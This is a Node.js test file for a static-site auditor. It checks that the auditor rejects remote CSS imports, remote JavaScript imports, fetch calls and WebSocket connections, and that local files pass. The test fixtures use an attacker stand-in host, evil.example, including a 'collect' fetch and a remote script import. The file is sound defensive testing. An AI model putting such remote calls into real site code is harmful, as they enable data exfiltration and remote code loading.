import test from 'node:test';
import assert from 'node:assert/strict';
import {mkdtemp,mkdir,writeFile,rm} from 'node:fs/promises';
import path from 'node:path';
import os from 'node:os';
import {auditStatic} from '../scripts/verify-yandex-static.mjs';
async function check(filename,body){
 const dir=await mkdtemp(path.join(os.tmpdir(),'sg-indirect-'));
 try{
  await mkdir(path.join(dir,'demo'));
  for(const f of ['index.html','404.html','demo/index.html'])await writeFile(path.join(dir,f),'<!doctype html><title>Test</title>');
  await writeFile(path.join(dir,'robots.txt'),'User-agent: *\nDisallow: /\n');
  await writeFile(path.join(dir,filename),body);
  return await auditStatic(dir);
 }finally{await rm(dir,{recursive:true,force:true});}
}
for(const [name,file,content,expected] of [
 ['CSS import URL','style.css','@import url("https://evil.example/a.css");','CSS @import forbidden'],
 ['CSS local import','style.css','@import "local.css";','CSS @import forbidden'],
 ['dynamic remote import','app.js','import("https://evil.example/a.js")','Remote JavaScript import forbidden'],
 ['static remote import','app.js','import x from "//evil.example/a.js";','Remote JavaScript import forbidden'],
 ['remote fetch','app.js','fetch("https://evil.example/collect")','Remote JavaScript network call forbidden'],
 ['remote websocket','app.js','new WebSocket("wss://evil.example/ws")','Remote realtime connection forbidden'],
])test(`reject ${name}`,async()=>{const r=await check(file,content);assert.equal(r.ok,false);assert.match(r.issues.join(' '),new RegExp(expected));});
test('local JS and CSS without network calls pass',async()=>{
 assert.equal((await check('app.js','const value = 3; console.log(value);')).ok,true);
 assert.equal((await check('style.css','body{color:#abc}')).ok,true);
});
